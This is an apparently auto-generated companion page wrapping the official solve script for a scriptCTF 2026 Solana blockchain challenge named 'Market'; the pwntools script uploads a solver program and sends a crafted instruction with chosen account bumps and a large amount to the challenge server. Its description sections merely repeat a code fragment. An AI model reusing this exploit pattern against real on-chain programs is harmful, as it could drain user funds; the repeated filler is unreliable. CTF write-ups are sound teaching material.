# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0349527D3BAF79FB`
> Repository: scriptCTF/scriptCTF2026-OfficialWriteups
> Original path: Blockchain/Market/src/solve/solve.py
> Source: https://github.com/scriptCTF/scriptCTF2026-OfficialWriteups/blob/1116819e74a78912a74a73a4dbbcfcf89be4ce05/Blockchain/Market/src/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

os.system('cargo build-sbf') r = remote("play.scriptsorcerers.xyz","10145") r.recvuntil(b'solver key: ')

## Concept

os.system('cargo build-sbf') r = remote("play.scriptsorcerers.xyz","10145") r.recvuntil(b'solver key: ')

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

os.system('cargo build-sbf') r = remote("play.scriptsorcerers.xyz","10145") r.recvuntil(b'solver key: ')

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *
from solders.pubkey import Pubkey as PublicKey
from solders.system_program import ID
import base58
from borsh_construct import CStruct, U8, U32, U64
import os
#os.system('cargo build-sbf')
r = remote('127.0.0.1',1337)
# r = remote("play.scriptsorcerers.xyz","10145")
solve = open('target/deploy/solve.so', 'rb').read()

r.recvuntil(b'program pubkey: ')
r.sendline(b'5PjDJaGfSPJj4tFzMRCiuuAasKg5n8dJKXKenhuwyexx')
r.recvuntil(b'program len: ')
r.sendline(str(len(solve)).encode())
r.send(solve)
r.recvuntil(b'program: ')
program = PublicKey(base58.b58decode(r.recvline().strip().decode()))
r.recvuntil(b'user: ')
user = PublicKey(base58.b58decode(r.recvline().strip().decode()))
print("User:" + str(user))
# r.recvuntil(b'solver key: ')

user_config, user_bump = PublicKey.find_program_address([bytes(user),b'USER'], program)
system_config, system_bump = PublicKey.find_program_address([b'CONFIG'], program)
treasury, treasury_bump = PublicKey.find_program_address([b'VAULT'], program)
item, item_bump = PublicKey.find_program_address([b'RUBBERDUCK'], program)
holding, holding_bump = PublicKey.find_program_address([bytes(user), b'HOLDING', bytes(item)], program)

PAYLOAD_SCHEMA = CStruct("user_bump" / U8, "user_id" / U32, "config_bump" / U8, "item_bump" / U8, "item_id" / U64, "treasury_bump" / U8, "holding_bump" / U8, "amount" / U64)

def makeInputPayload(user_bump, user_id, config_bump, item_bump, item_id, treasury_bump, holding_bump, amount):
    return PAYLOAD_SCHEMA.build({"user_bump":user_bump, "user_id": user_id, "config_bump":config_bump, "item_bump":item_bump, "item_id":item_id, "treasury_bump":treasury_bump, "holding_bump":holding_bump, "amount": amount})

input_payload = makeInputPayload(user_bump, 1337, system_bump ,item_bump, 1337, treasury_bump, holding_bump, 4500000000)

r.sendline(b'8') # Number of accounts
# r.send(b'5') # Number of accounts
print(program)
r.sendline(b'x ' + str(program).encode())
r.sendline(b'ws ' + str(user).encode()) # Signer
r.sendline(b'w ' + str(user_config).encode())
r.sendline(b'w ' + str(system_config).encode())
r.sendline(b'w ' + str(treasury).encode())
r.sendline(b'w ' + str(holding).encode())
r.sendline(b'w ' + str(item).encode())
r.sendline(b'x ' + str(ID).encode())
r.sendline(str(len(input_payload)).encode())
r.send(input_payload)
# r.readuntil(b'1337 h4x0r: ')
# print(r.readline().strip())
r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `scriptCTF/scriptCTF2026-OfficialWriteups`
- Path: `Blockchain/Market/src/solve/solve.py`
- Commit: `1116819e74a78912a74a73a4dbbcfcf89be4ce05`
- URL: https://github.com/scriptCTF/scriptCTF2026-OfficialWriteups/blob/1116819e74a78912a74a73a4dbbcfcf89be4ce05/Blockchain/Market/src/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
